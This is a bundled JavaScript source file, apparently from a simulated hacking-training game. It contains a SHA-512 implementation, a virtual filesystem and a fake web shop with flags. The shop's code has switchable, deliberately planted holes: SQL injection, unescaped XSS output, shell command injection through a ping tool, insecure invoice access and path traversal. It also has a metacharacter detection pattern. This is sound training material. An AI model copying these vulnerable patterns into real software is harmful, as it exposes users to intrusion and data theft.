        const s0h = xh >>> 1 ^ xl << 31 ^ xh >>> 8 ^ xl << 24 ^ xh >>> 7;
        const s0l = xh << 31 ^ xl >>> 1 ^ xh << 24 ^ xl >>> 8 ^ xh << 25 ^ xl >>> 7;
        const s1h = yh >>> 19 ^ yl << 13 ^ yh << 3 ^ yl >>> 29 ^ yh >>> 6;
        const s1l = yh << 13 ^ yl >>> 19 ^ yh >>> 29 ^ yl << 3 ^ yh << 26 ^ yl >>> 6;
        const lo = Wl[j + 9 & 15] + Wl[j] + (s0l >>> 0) + (s1l >>> 0);
        Wh[j] = Wh[j + 9 & 15] + Wh[j] + s0h + s1h + (lo / 2 ** 32 | 0);
        Wl[j] = lo;
      }
      const S1h = Eh >>> 14 ^ El << 18 ^ Eh >>> 18 ^ El << 14 ^ Eh << 23 ^ El >>> 9;
      const S1l = Eh << 18 ^ El >>> 14 ^ Eh << 14 ^ El >>> 18 ^ Eh >>> 9 ^ El << 23;
      const t1l = (Hl >>> 0) + SHA512_K[2 * i + 1] + Wl[j] + ((Gl ^ El & (Fl ^ Gl)) >>> 0) + (S1l >>> 0);
      const T1h = Hh + SHA512_K[2 * i] + Wh[j] + (Gh ^ Eh & (Fh ^ Gh)) + S1h;
      const S0h = Ah >>> 28 ^ Al << 4 ^ Ah << 30 ^ Al >>> 2 ^ Ah << 25 ^ Al >>> 7;
      const S0l = Ah << 4 ^ Al >>> 28 ^ Ah >>> 2 ^ Al << 30 ^ Ah >>> 7 ^ Al << 25;
      const MAJh = Ah & Bh ^ Ch & (Ah ^ Bh);
      const MAJl = Al & Bl ^ Cl & (Al ^ Bl);
      Hh = Gh;
      Hl = Gl;
      Gh = Fh;
      Gl = Fl;
      Fh = Eh;
      Fl = El;
      const el2 = (Dl >>> 0) + t1l;
      Eh = Dh + T1h + (el2 / 2 ** 32 | 0) | 0;
      El = el2 | 0;
      Dh = Ch;
      Dl = Cl;
      Ch = Bh;
      Cl = Bl;
      Bh = Ah;
      Bl = Al;
      const al = t1l + (S0l >>> 0) + (MAJl >>> 0);
      Ah = T1h + S0h + MAJh + (al / 2 ** 32 | 0) | 0;
      Al = al | 0;
    }
    let l = (S[1] >>> 0) + (Al >>> 0);
    S[0] += Ah + (l / 2 ** 32 | 0);
    S[1] = l;
    l = (S[3] >>> 0) + (Bl >>> 0);
    S[2] += Bh + (l / 2 ** 32 | 0);
    S[3] = l;
    l = (S[5] >>> 0) + (Cl >>> 0);
    S[4] += Ch + (l / 2 ** 32 | 0);
    S[5] = l;
    l = (S[7] >>> 0) + (Dl >>> 0);
    S[6] += Dh + (l / 2 ** 32 | 0);
    S[7] = l;
    l = (S[9] >>> 0) + (El >>> 0);
    S[8] += Eh + (l / 2 ** 32 | 0);
    S[9] = l;
    l = (S[11] >>> 0) + (Fl >>> 0);
    S[10] += Fh + (l / 2 ** 32 | 0);
    S[11] = l;
    l = (S[13] >>> 0) + (Gl >>> 0);
    S[12] += Gh + (l / 2 ** 32 | 0);
    S[13] = l;
    l = (S[15] >>> 0) + (Hl >>> 0);
    S[14] += Hh + (l / 2 ** 32 | 0);
    S[15] = l;
  }
  function sha512PaddedWord(input, len, pos) {
    if (pos + 4 <= len)
      return input[pos] << 24 | input[pos + 1] << 16 | input[pos + 2] << 8 | input[pos + 3];
    let word = 0;
    for (let k = 0; k < 4 && pos + k <= len; k++)
      word |= (pos + k < len ? input[pos + k] : 128) << 24 - 8 * k;
    return word;
  }
  function sha512OneShotCore(input, len, IV, outputLen, S, Wh, Wl) {
    S.set(IV);
    const end = len < 112 ? 128 : 256;
    for (let block = 0; block < end; block += 128) {
      for (let i = 0; i < 16; i++) {
        Wh[i] = sha512PaddedWord(input, len, block + i * 8);
        Wl[i] = sha512PaddedWord(input, len, block + i * 8 + 4);
      }
      if (block + 128 === end)
        Wl[15] = len * 8;
      sha512Compress(S, Wh, Wl);
    }
    const out = new Uint8Array(outputLen);
    for (let pos = 0; pos < outputLen; pos += 4)
      setBig32(out, pos, S[pos >>> 2]);
    return out;
  }
  function sha512HashOneShot(input, len, IV, outputLen) {
    const shared = !sha512OneShotBusy;
    const S = shared ? SHA512_S : new Int32Array(16);
    const Wh = shared ? SHA512_W_H : new Uint32Array(16);
    const Wl = shared ? SHA512_W_L : new Uint32Array(16);
    if (shared)
      sha512OneShotBusy = true;
    try {
      return sha512OneShotCore(input, len, IV, outputLen, S, Wh, Wl);
    } finally {
      clean(S, Wh, Wl);
      if (shared)
        sha512OneShotBusy = false;
    }
  }
  function sha512Wrap(stateful, IV) {
    const outputLen = stateful.outputLen;
    return _wrapShortHash(stateful, 239, (input, len) => sha512HashOneShot(input, len, IV, outputLen));
  }
  var SHA2_64B = class extends HashMD {
    // Chaining value as sixteen high/low u32 halves: Ah, Al, Bh, Bl, ..., Hh, Hl. The shared
    // compressor updates it in place, so `process()` copies no state in or out. Int32Array matches
    // the compressor's other callers (one element type at every call site).
    S;
    constructor(outputLen, IV) {
      super(128, outputLen, 16, false);
      this.S = new Int32Array(IV);
    }
    get() {
      return this.S;
    }
    _cloneInto(to) {
      (to ||= new this.constructor()).S.set(this.S);
      return this._cloneIntoMeta(to);
    }
    process(view, offset) {
      for (let i = 0; i < 16; i++, offset += 8) {
        SHA512_W_H[i] = view.getUint32(offset);
        SHA512_W_L[i] = view.getUint32(offset + 4);
      }
      sha512Compress(this.S, SHA512_W_H, SHA512_W_L);
    }
    roundClean() {
      clean(SHA512_W_H, SHA512_W_L);
    }
    destroy() {
      this.destroyed = true;
      clean(this.buffer, this.S);
    }
  };
  var _SHA512 = class extends SHA2_64B {
    constructor() {
      super(64, SHA512_IV);
    }
  };
  var sha256 = /* @__PURE__ */ sha256Wrap(
    /* @__PURE__ */ _createHasher(() => new _SHA256(), /* @__PURE__ */ oidNist(1)),
    SHA256_IV
  );
  var sha512 = /* @__PURE__ */ sha512Wrap(
    /* @__PURE__ */ _createHasher(() => new _SHA512(), /* @__PURE__ */ oidNist(3)),
    SHA512_IV
  );

  // src/engine/util.js
  var enc = (s2) => new TextEncoder().encode(s2);
  var md52 = (s2) => bytesToHex(md5(enc(s2)));
  var sha12 = (s2) => bytesToHex(sha1(enc(s2)));
  var sha2562 = (s2) => bytesToHex(sha256(enc(s2)));
  var sha5122 = (s2) => bytesToHex(sha512(enc(s2)));
  var b64e = (s2) => btoa(String.fromCharCode(...enc(s2)));
  var b64d = (s2) => new TextDecoder().decode(Uint8Array.from(atob(s2.replace(/\s+/g, "")), (c3) => c3.charCodeAt(0)));
  var col = (n) => (s2) => `\x1B[${n}m${s2}\x1B[0m`;
  var c = { red: col(31), green: col(32), yellow: col(33), blue: col(34), magenta: col(35), cyan: col(36), dim: col(90), accent: col(95), bold: col(1) };
  var DESKTOP = { theme: "BlackArch-red" };
  var strip = (s2) => s2.replace(/\x1b\[\d+m/g, "");
  var esc = (s2) => String(s2 ?? "").replace(/[&<>"']/g, (m2) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[m2]);
  var pad = (s2, n) => String(s2).padEnd(n);
  var lpad = (s2, n) => String(s2).padStart(n);
  var pick = (a) => a[Math.floor(Math.random() * a.length)];
  var rand = (a, b) => a + Math.floor(Math.random() * (b - a + 1));
  var MON = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  var p2 = (n) => String(n).padStart(2, "0");
  var hms = (t2) => {
    const d = new Date(t2);
    return `${p2(d.getHours())}:${p2(d.getMinutes())}:${p2(d.getSeconds())}`;
  };
  var syslogDate = (t2) => {
    const d = new Date(t2);
    return `${MON[d.getMonth()]} ${String(d.getDate()).padStart(2)} ${hms(t2)}`;
  };
  var lsDate = (t2) => {
    const d = new Date(t2);
    return `${MON[d.getMonth()]} ${String(d.getDate()).padStart(2)} ${p2(d.getHours())}:${p2(d.getMinutes())}`;
  };
  var clfDate = (t2) => {
    const d = new Date(t2);
    return `${p2(d.getDate())}/${MON[d.getMonth()]}/${d.getFullYear()}:${hms(t2)} +0000`;
  };
  var isIp = (s2) => /^\d{1,3}(\.\d{1,3}){3}$/.test(s2);
  var net24 = (ip) => ip.split(".").slice(0, 3).join(".");
  var ipn = (ip) => ip.split(".").reduce((a, b) => a * 256 + +b, 0);
  var inCidr = (ip, cidr) => {
    if (cidr === "any") return true;
    const [n, m2 = "32"] = cidr.split("/");
    if (!isIp(n) || !isIp(ip)) return false;
    const size = 2 ** (32 - +m2);
    return Math.floor(ipn(ip) / size) === Math.floor(ipn(n) / size);
  };

  // src/engine/web.js
  var SQL = null;
  var setSQL = (s2) => {
    SQL = s2;
  };
  var newDb = () => new SQL.Database();
  var rows = (db, sql, p) => {
    const r = db.exec(sql, p);
    return r.length ? { cols: r[0].columns, rows: r[0].values } : { cols: [], rows: [] };
  };
  var CSS = `body{font:15px/1.5 system-ui,sans-serif;margin:0;background:#f6f4ef;color:#23211d}header{background:#234236;color:#fff;padding:14px 26px;display:flex;gap:20px;align-items:center}header b{font-size:18px;margin-right:auto}header a{color:#cfe3d6;text-decoration:none}main{max-width:760px;margin:26px auto;padding:0 22px}h1{font-size:24px;margin:0 0 14px}table{border-collapse:collapse;width:100%;background:#fff}td,th{border:1px solid #ddd8cc;padding:8px 10px;text-align:left}input,textarea,select{font:inherit;padding:8px 10px;border:1px solid #b9b3a4;border-radius:4px;width:280px;max-width:100%}button{font:inherit;padding:8px 16px;background:#234236;color:#fff;border:0;border-radius:4px;cursor:pointer}label{display:block;margin:12px 0 4px;font-weight:600}.err{background:#fbe6e2;border-left:4px solid #b3412c;padding:10px 14px;margin:12px 0;white-space:pre-wrap;font-family:monospace}.ok{background:#e2f1e5;border-left:4px solid #2f7a45;padding:10px 14px;margin:12px 0}pre{background:#23211d;color:#e8e4d9;padding:12px;overflow:auto}.rev{background:#fff;border:1px solid #ddd8cc;padding:10px 14px;margin:10px 0}`;
  var ShopSite = class {
    constructor(o = {}) {
      this.o = { users: [], secret: "FLAG{none}", ...o };
      this.sess = {};
      this.n = 1;
      this.vuln = {};
      const db = this.db = newDb();
      db.run(`CREATE TABLE products(id INTEGER, name TEXT, category TEXT, price TEXT);
      INSERT INTO products VALUES(1,'Trail pack 35L','bags','89.00'),(2,'Day sling','bags','34.00'),(3,'Steel bottle','camp','21.00'),(4,'Gas stove','camp','47.50'),(5,'Rope 40m','climb','112.00'),(6,'Chalk bag','climb','18.00');
      CREATE TABLE users(id INTEGER, name TEXT, password TEXT, role TEXT);
      CREATE TABLE invoices(id INTEGER, owner TEXT, total TEXT, card TEXT, note TEXT);
      CREATE TABLE reviews(id INTEGER, author TEXT, body TEXT);
      INSERT INTO reviews VALUES(1,'nora','Strap is comfy, zip feels solid.');`);
      this.o.users.forEach((u, i) => db.run("INSERT INTO users VALUES(?,?,?,?)", [i + 1, u.name, md52(u.pass), u.role || "customer"]));
      (this.o.invoices || [[1041, "nora", "89.00", "**** 4410", ""], [1042, "sam", "159.50", "**** 9034", ""], [1043, "admin", "0.00", "-", this.o.invoiceFlag || "internal test order"]]).forEach((r) => db.run("INSERT INTO invoices VALUES(?,?,?,?,?)", r));
    }
    static files(o = {}) {
      const v = { unsafe_sql: "yes", escape_html: "no", ping_tool: "on", check_invoice_owner: "no", safe_downloads: "no", ...o };
      return {
        "/etc/shop/shop.conf": { c: `# Tayri Gear shop settings. Restart nginx after a change.
# unsafe_sql: yes builds queries by gluing text together, no uses parameters
${Object.entries(v).map(([k, x]) => `${k} = ${x}`).join("\n")}
`, owner: "root" },
        "/var/www/shop/manuals/stove.txt": "Gas stove manual\n1. Attach the canister outdoors.\n2. Open the valve a quarter turn.\n3. Light it from the side.\n",
        "/var/www/shop/config.php": { c: `<?php
$db_host = "10.10.20.30";
$db_user = "shop";
$db_pass = "${o.dbPass || "Gravel-Otter-19"}";
`, owner: "www-data", mode: 416 }
      };
    }
    reload(h2) {
      const c3 = h2.parseConf("/etc/shop/shop.conf");
      this.vuln = { sqli: c3.unsafe_sql === "yes", xss: c3.escape_html === "no", cmdi: c3.ping_tool === "on", idor: c3.check_invoice_owner === "no", lfi: c3.safe_downloads === "no" };
    }
    page(title, body2, s2) {
      return `<!doctype html><title>${esc(title)}</title><style>${CSS}</style><header><b>Tayri Gear</b><a href="/">Shop</a><a href="/reviews">Reviews</a><a href="/search">Search</a>${s2 ? `<a href="/invoice?id=${this.db.exec("SELECT id FROM invoices WHERE owner=?", [s2.name])[0]?.values[0][0] ?? 1041}">My invoice</a>${s2.role === "admin" ? '<a href="/admin">Admin</a>' : ""}<a href="/logout">Log out ${esc(s2.name)}</a>` : '<a href="/login">Log in</a>'}</header><main>${body2}</main>`;
    }
    async handle(q, h2) {
      const s2 = this.sess[q.cookies.session], P = (t2, b, x = {}) => ({ body: this.page(t2, b, s2), ...x }), go = (to, hd = {}) => ({ status: 302, headers: { Location: to, ...hd }, body: "" });
      const tidy = (x) => esc(x);
      switch (q.path.replace(/(.)\/$/, "$1")) {
        case "/":
          return P("Tayri Gear", `<h1>Outdoor gear, small batches</h1><p>Browse by <a href="/products?category=bags">bags</a>, <a href="/products?category=camp">camp</a> or <a href="/products?category=climb">climb</a>. Need a manual? <a href="/download?file=stove.txt">Stove manual</a>.</p>${this.o.comment ? `<!-- ${this.o.comment} -->` : ""}`);
        case "/robots.txt":
          return { body: `User-agent: *
Disallow: /admin
Disallow: /backup
`, headers: { "Content-Type": "text/plain" } };
        case "/backup":
          return this.o.backup ? { body: `<h1>Index of /backup</h1><a href="/backup/notes.txt">notes.txt</a>` } : { status: 403, body: "<h1>403 Forbidden</h1>" };
        case "/backup/notes.txt":
          return this.o.backup ? { body: this.o.backup, headers: { "Content-Type": "text/plain" } } : { status: 404, body: "<h1>404 Not Found</h1>" };
        case "/products": {
          const cat = q.q.category || "bags";
          let r;
          try {
            r = this.vuln.sqli ? rows(this.db, `SELECT id, name, price FROM products WHERE category = '${cat}'`) : rows(this.db, "SELECT id, name, price FROM products WHERE category = ?", [cat]);
          } catch (e) {
            return P("Error", `<h1>Something broke</h1><div class="err">SQL error: ${tidy(e.message)}
Query: SELECT id, name, price FROM products WHERE category = '${tidy(cat)}'</div>`, { status: 500 });
          }
          return P("Products", `<h1>Category: ${tidy(cat.slice(0, 40))}</h1><table><tr><th>No.</th><th>Item</th><th>Price</th></tr>${r.rows.map((x) => `<tr>${x.map((y) => `<td>${tidy(y)}</td>`).join("")}</tr>`).join("")}</table>${r.rows.length ? "" : "<p>Nothing in this category.</p>"}`);
        }
        case "/login": {
          const form = (m2 = "") => `<h1>Log in</h1>${m2}<form method="post" action="/login"><label for="u">User name</label><input id="u" name="user" autocomplete="off"><label for="p">Password</label><input id="p" name="pass" type="password"><p><button>Log in</button></p></form>`;
          if (q.method !== "POST") return P("Log in", form());
          const { user = "", pass = "" } = q.form;
          let r;
          const glued = `SELECT id, name, role FROM users WHERE name = '${user}' AND password = '${md52(pass)}'`;
          try {
            r = this.vuln.sqli ? rows(this.db, glued) : rows(this.db, "SELECT id, name, role FROM users WHERE name = ? AND password = ?", [user, md52(pass)]);
          } catch (e) {
            return P("Log in", form(`<div class="err">SQL error: ${tidy(e.message)}
Query: ${tidy(glued)}</div>`), { status: 500 });
          }
          if (!r.rows.length) return P("Log in", form('<div class="err">Wrong user name or password.</div>'), { status: 401 });
          const [, name, role] = r.rows[0], sid = md52(String(Math.random()));
          this.sess[sid] = { name, role };
          h2.w.emit("weblogin", { user: name, role, sqli: /['"]/.test(user), ip: q.ip });
          return go(role === "admin" ? "/admin" : "/", { "Set-Cookie": `session=${sid}` });
        }
        case "/logout":
          delete this.sess[q.cookies.session];
          return go("/", { "Set-Cookie": "session=" });
        case "/search": {
          const t2 = q.q.q || "";
          const r = rows(this.db, "SELECT id,name,price FROM products WHERE name LIKE ?", ["%" + t2 + "%"]);
          return P("Search", `<h1>Search</h1><form action="/search"><input name="q" value="${tidy(t2)}" aria-label="Search"> <button>Search</button></form>${t2 ? `<p>Results for: ${this.vuln.xss ? t2 : tidy(t2)}</p><ul>${r.rows.map((x) => `<li>${tidy(x[1])}, ${tidy(x[2])}</li>`).join("") || "<li>No matches</li>"}</ul>` : ""}`);
        }
        case "/reviews": {
          if (q.method === "POST") {
            this.db.run("INSERT INTO reviews VALUES(?,?,?)", [++this.n, (q.form.author || "guest").slice(0, 30), q.form.body || ""]);
            h2.w.emit("review", { body: q.form.body, host: h2.name });
            return go("/reviews");
          }
          const r = rows(this.db, "SELECT author, body FROM reviews ORDER BY id");
          return P("Reviews", `<h1>Reviews</h1>${r.rows.map(([a, b]) => `<div class="rev"><b>${tidy(a)}</b><br>${this.vuln.xss ? b : tidy(b)}</div>`).join("")}<form method="post" action="/reviews"><label for="a">Name</label><input id="a" name="author"><label for="b">Review</label><textarea id="b" name="body" rows="4"></textarea><p><button>Post review</button></p></form>`);
        }
        case "/invoice": {
          if (!s2) return go("/login");
          const r = rows(this.db, "SELECT * FROM invoices WHERE id = ?", [q.q.id || ""]).rows[0];
          if (!r) return P("Invoice", "<h1>No such invoice</h1>", { status: 404 });
          if (!this.vuln.idor && r[1] !== s2.name) return P("Invoice", "<h1>403</h1><p>This invoice belongs to someone else.</p>", { status: 403 });
          if (r[1] !== s2.name) h2.w.emit("idor", { owner: r[1], by: s2.name });
          return P("Invoice", `<h1>Invoice ${tidy(r[0])}</h1><table><tr><th>Customer</th><td>${tidy(r[1])}</td></tr><tr><th>Total</th><td>${tidy(r[2])}</td></tr><tr><th>Card</th><td>${tidy(r[3])}</td></tr><tr><th>Note</th><td>${tidy(r[4])}</td></tr></table>`);
        }
        case "/download": {
          const f = q.q.file || "";
          const p = ("/var/www/shop/manuals/" + f).split("/").reduce((a, x) => x === ".." ? a.slice(0, -1) : x && x !== "." ? [...a, x] : a, []), full = "/" + p.join("/");
          if (!this.vuln.lfi && !full.startsWith("/var/www/shop/manuals/")) return { status: 400, body: "<h1>400</h1><p>Bad file name.</p>" };
          const n = h2.fs.get(full);
          if (!n || n.type === "d") return { status: 404, body: `<h1>404</h1><p>No file at ${tidy(full)}</p>` };
          if (!h2.fs.can(h2.users["www-data"], full, "r")) return { status: 403, body: `<h1>403</h1><p>Permission denied: ${tidy(full)}</p>` };
          if (!full.startsWith("/var/www/shop/manuals/")) h2.w.emit("lfi", { path: full });
          return { body: n.content, headers: { "Content-Type": "text/plain" } };
        }
        case "/admin":
          if (s2?.role !== "admin") return P("Admin", "<h1>403</h1><p>Admins only.</p>", { status: 403 });
          h2.w.emit("admin", { ip: q.ip });
          return P("Admin", `<h1>Admin</h1><div class="ok">Signed in as ${tidy(s2.name)}. ${tidy(this.o.secret)}</div>${this.vuln.cmdi ? '<p>Tools: <a href="/admin/ping">Ping a supplier host</a></p>' : ""}<h1>Customers</h1><table><tr><th>Name</th><th>Role</th></tr>${rows(this.db, "SELECT name, role FROM users").rows.map((x) => `<tr><td>${tidy(x[0])}</td><td>${tidy(x[1])}</td></tr>`).join("")}</table>`);
        case "/admin/ping": {
          if (s2?.role !== "admin" && !this.o.openPing) return P("Admin", "<h1>403</h1><p>Admins only.</p>", { status: 403 });
          if (!this.vuln.cmdi) return P("Ping", "<h1>404</h1><p>This tool is switched off.</p>", { status: 404 });
          let o = "";
          const host = q.method === "POST" ? q.form.host : q.q.host;
          if (host) {
            const cmd = `ping -c 1 ${host}`;
            if (/[;&|`$\n]/.test(host)) {
              h2.w.log(h2, "proc", `audit: EXECVE ppid=nginx uid=33 a0="sh" a1="-c" a2="${cmd}"`, { type: "webcmd", sev: "high", user: "www-data", ip: q.ip });
            }
            const r = await h2.w.run(h2, "www-data", cmd, { cwd: "/var/www/shop" });
            o = `<pre>$ ${tidy(cmd)}
${tidy(r.out.replace(/\x1b\[\d+m/g, ""))}</pre>`;
            h2.w.emit("ping", { host, out: r.out });
          }
          return P("Ping", `<h1>Ping a supplier host</h1><form method="post" action="/admin/ping"><label for="h">Host</label><input id="h" name="host" autocomplete="off"> <button>Ping</button></form>${o}`);
        }
      }
      if (this.o.routes?.[q.path]) return this.o.routes[q.path](q, h2, this);
      return { status: 404, body: "<h1>404 Not Found</h1><hr>nginx" };
    }
  };

  // src/ui/dom.js
  function h(tag, props = {}, ...kids) {
    const e = document.createElement(tag);
    for (const [k, v] of Object.entries(props || {})) {
      if (k === "class") e.className = v;
      else if (k === "html") e.innerHTML = v;
      else if (k === "text") e.textContent = v;
      else if (k === "style" && typeof v === "object") Object.assign(e.style, v);
      else if (k.startsWith("on") && typeof v === "function") e.addEventListener(k.slice(2), v);
      else if (v === true) e.setAttribute(k, "");
      else if (v !== false && v != null) e.setAttribute(k, v);
    }
    for (const c3 of kids.flat()) if (c3 != null && c3 !== false) e.append(c3.nodeType ? c3 : document.createTextNode(String(c3)));
    return e;
  }
  var el = (sel, r = document) => r.querySelector(sel);
  var esc2 = (s2) => String(s2 ?? "").replace(/[&<>"]/g, (m2) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" })[m2]);
  var AN = { 1: "bold", 31: "red", 32: "green", 33: "yellow", 34: "blue", 35: "magenta", 36: "cyan", 90: "dim", 95: "accent" };
  function ansi(s2) {
    let out = "", open = 0;
    const parts = String(s2).split(/\x1b\[(\d+)m/);
    for (let i = 0; i < parts.length; i++) {
      if (i % 2 === 0) out += esc2(parts[i]);
      else {
        const code = +parts[i];
        if (code === 0) {
          while (open--) out += "</span>";
          open = 0;
        } else if (AN[code]) {
          out += `<span class="an-${AN[code]}">`;
          open++;
        }
      }
    }
    while (open-- > 0) out += "</span>";
    return out;
  }
  function md(s2) {
    return String(s2).split("\n\n").map(
      (p) => "<p>" + esc2(p).replace(/`([^`]+)`/g, (_, c3) => `<code>${c3}</code>`).replace(/\*\*([^*]+)\*\*/g, "<strong>$1</strong>").replace(/\n-\s/g, "<br>\u2022 ").replace(/\n/g, "<br>") + "</p>"
    ).join("");
  }
  var fmtClock = (d = /* @__PURE__ */ new Date()) => `${String(d.getHours()).padStart(2, "0")}:${String(d.getMinutes()).padStart(2, "0")}`;

  // src/ui/logo.js
  var LOGO = `<svg viewBox="0 0 128 164" fill="none" xmlns="http://www.w3.org/2000/svg">
  <defs>
    <linearGradient id="arGr" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="#e42442"/><stop offset="1" stop-color="#a5112a"/></linearGradient>
    <linearGradient id="blGr" x1="0" y1="0" x2="1" y2="0"><stop offset="0" stop-color="#565a62"/><stop offset=".22" stop-color="#b4b8bf"/><stop offset=".44" stop-color="#eef0f3"/><stop offset=".6" stop-color="#c0c4ca"/><stop offset=".82" stop-color="#6b6f77"/><stop offset="1" stop-color="#43474e"/></linearGradient>
    <linearGradient id="hdGr" x1="0" y1="0" x2="1" y2="0"><stop offset="0" stop-color="#17171a"/><stop offset=".5" stop-color="#34343a"/><stop offset="1" stop-color="#121214"/></linearGradient>
    <linearGradient id="tsGr" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="#3b3b42"/><stop offset="1" stop-color="#1a1a1e"/></linearGradient>
  </defs>
  <path d="M64 16 C72 52 92 118 106 142 L70 142 L64 127 L58 142 L22 142 C36 118 56 52 64 16 Z" fill="url(#arGr)"/>
  <path d="M61.2 52 L66.8 52 L65.4 149 L64 159 L62.6 149 Z" fill="url(#blGr)"/>
  <path d="M62.1 55 L63 147" stroke="#f4f6f9" stroke-width=".7" stroke-linecap="round" opacity=".7"/>
  <path d="M66 55 L64.9 146" stroke="#3a3d43" stroke-width=".8" stroke-linecap="round"/>
  <rect x="61" y="48.5" width="6" height="4" fill="#9c824a"/>
  <ellipse cx="64" cy="50" rx="14" ry="3.7" fill="url(#tsGr)" stroke="#0d0d0f" stroke-width=".8"/>
  <ellipse cx="64" cy="49.4" rx="12.6" ry="2.7" fill="none" stroke="#565660" stroke-width=".6" opacity=".55"/>
  <rect x="57.4" y="44.5" width="13.2" height="3.4" rx="1" fill="#26262b"/>
  <rect x="58" y="14.5" width="12" height="31" rx="3.4" fill="url(#hdGr)" stroke="#0c0c0e" stroke-width=".8"/>
  <g stroke="#0b0b0d" stroke-width="1.5" stroke-linecap="round"><path d="M58.6 19 L69.4 25 M58.6 25 L69.4 31 M58.6 31 L69.4 37 M58.6 37 L69.4 43"/><path d="M69.4 19 L58.6 25 M69.4 25 L58.6 31 M69.4 31 L58.6 37 M69.4 37 L58.6 43"/></g>
  <g stroke="#4c4c53" stroke-width=".6" stroke-linecap="round" opacity=".8"><path d="M58.6 20 L69.4 26 M58.6 26 L69.4 32 M58.6 32 L69.4 38 M58.6 38 L69.4 44"/><path d="M69.4 20 L58.6 26 M69.4 26 L58.6 32 M69.4 32 L58.6 38 M69.4 38 L58.6 44"/></g>
  <rect x="56.8" y="10.5" width="14.4" height="5" rx="2.2" fill="#19191c" stroke="#0c0c0e" stroke-width=".8"/>
</svg>`;

  // src/ui/icons.js
  var s = (p, vb = "0 0 24 24") => `<svg viewBox="${vb}" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">${p}</svg>`;
  var ICON = {
    arch: LOGO,
    term: s('<rect x="3" y="4" width="18" height="16" rx="2"/><path d="M7 9l3 3-3 3M13 15h4"/>'),
    book: s('<path d="M4 5a2 2 0 0 1 2-2h13v16H6a2 2 0 0 0-2 2z"/><path d="M19 3v18"/>'),
    glossary: s('<path d="M4 4h11a3 3 0 0 1 3 3v13H7a3 3 0 0 1-3-3z"/><path d="M8 15l3-7 3 7M9 13h4"/>'),
    back: s('<path d="M15 5l-7 7 7 7"/>'),
    target: s('<circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="4"/><circle cx="12" cy="12" r="1"/>'),
    shield: s('<path d="M12 3l7 3v6c0 4.5-3 7.5-7 9-4-1.5-7-4.5-7-9V6z"/><path d="M9 12l2 2 4-4"/>'),
    swords: s('<path d="M14.5 3H19v4.5L8 18.5 4.5 15z"/><path d="M9.5 3H5v4.5L16 18.5 19.5 15z"/>'),
    log: s('<path d="M4 5h16M4 9h16M4 13h10M4 17h13"/>'),
    bell: s('<path d="M6 9a6 6 0 0 1 12 0c0 5 2 6 2 6H4s2-1 2-6"/><path d="M10 20a2 2 0 0 0 4 0"/>'),
    map: s('<path d="M9 4 3 6v14l6-2 6 2 6-2V4l-6 2z"/><path d="M9 4v14M15 6v14"/>'),
    grid: s('<rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/>'),
    server: s('<rect x="3" y="4" width="18" height="7" rx="1.5"/><rect x="3" y="13" width="18" height="7" rx="1.5"/><path d="M7 7.5h.01M7 16.5h.01"/>'),
    user: s('<circle cx="12" cy="8" r="4"/><path d="M4 21c0-4 4-6 8-6s8 2 8 6"/>'),
    db: s('<ellipse cx="12" cy="5" rx="8" ry="3"/><path d="M4 5v14c0 1.7 3.6 3 8 3s8-1.3 8-3V5"/><path d="M4 12c0 1.7 3.6 3 8 3s8-1.3 8-3"/>'),
    flag: s('<path d="M5 21V4M5 4h11l-2 4 2 4H5"/>'),
    help: s('<circle cx="12" cy="12" r="9"/><path d="M9.5 9a2.5 2.5 0 0 1 4.5 1.5c0 1.5-2 2-2 3"/><path d="M12 17h.01"/>'),
    edit: s('<path d="M4 20h4L19 9l-4-4L4 16z"/><path d="M14 6l4 4"/>'),
    palette: s('<path d="M12 3a9 9 0 1 0 0 18c1.2 0 1.8-.8 1.8-1.7 0-1.3-1-1.5-1-2.6 0-.9.7-1.5 1.7-1.5H17a4 4 0 0 0 4-4C21 6.6 17 3 12 3z"/><path d="M7.5 12h.01M9.5 7.8h.01M14.5 7.8h.01"/>'),
    x: s('<path d="M6 6l12 12M18 6 6 18"/>'),
    min: s('<path d="M5 12h14"/>'),
    play: s('<path d="M7 5l12 7-12 7z"/>'),
    check: s('<path d="M4 12l5 5L20 6"/>')
  };
  var roleIcon = (h2) => h2.kind === "you" ? ICON.user : h2.role?.match(/data|sql/i) ? ICON.db : ICON.server;

  // src/engine/fs.js
  var norm = (p, cwd = "/", home = "/root") => {
    if (p === "~" || p.startsWith("~/")) p = home + p.slice(1);
    if (!p.startsWith("/")) p = cwd + "/" + p;
    const out = [];
    for (const s2 of p.split("/")) {
      if (!s2 || s2 === ".") continue;
      if (s2 === "..") out.pop();
      else out.push(s2);
    }
    return "/" + out.join("/");
  };
  var dirname = (p) => p.replace(/\/[^/]*$/, "") || "/";
  var basename = (p) => p.replace(/.*\//, "") || "/";
  var FS = class {
    constructor(t2 = Date.now()) {
      this.t = t2;
      this.n = /* @__PURE__ */ new Map([["/", { type: "d", mode: 493, owner: "root", group: "root", mtime: t2 }]]);
    }
    get(p) {
      return this.n.get(p);
    }
    mkdirp(p, o = {}) {
      let cur = "";
      for (const s2 of p.split("/").filter(Boolean)) {
        cur += "/" + s2;
        if (!this.n.has(cur)) this.n.set(cur, { type: "d", mode: 493, owner: "root", group: "root", mtime: this.t, ...o });
      }
      return this.n.get(p);
    }
    put(p, content, o = {}) {
      this.mkdirp(dirname(p));
      const old = this.n.get(p);
      if (old && old.type === "d") throw new Error("Is a directory");
      const node = old ? Object.assign(old, { content, mtime: Date.now() }, o) : { type: "f", mode: 420, owner: "root", group: o.owner || "root", content, mtime: this.t, ...o };
      this.n.set(p, node);
      return node;
    }
    read(p) {
      return this.n.get(p)?.content ?? "";
    }
    append(p, s2) {
      const n = this.n.get(p);
      if (n) {
        n.content += s2;
        n.mtime = Date.now();
      } else this.put(p, s2);
    }
    list(p) {
      const pre = p === "/" ? "/" : p + "/";
      const out = [];
      for (const k of this.n.keys()) if (k !== "/" && k.startsWith(pre) && !k.slice(pre.length).includes("/")) out.push(k.slice(pre.length));
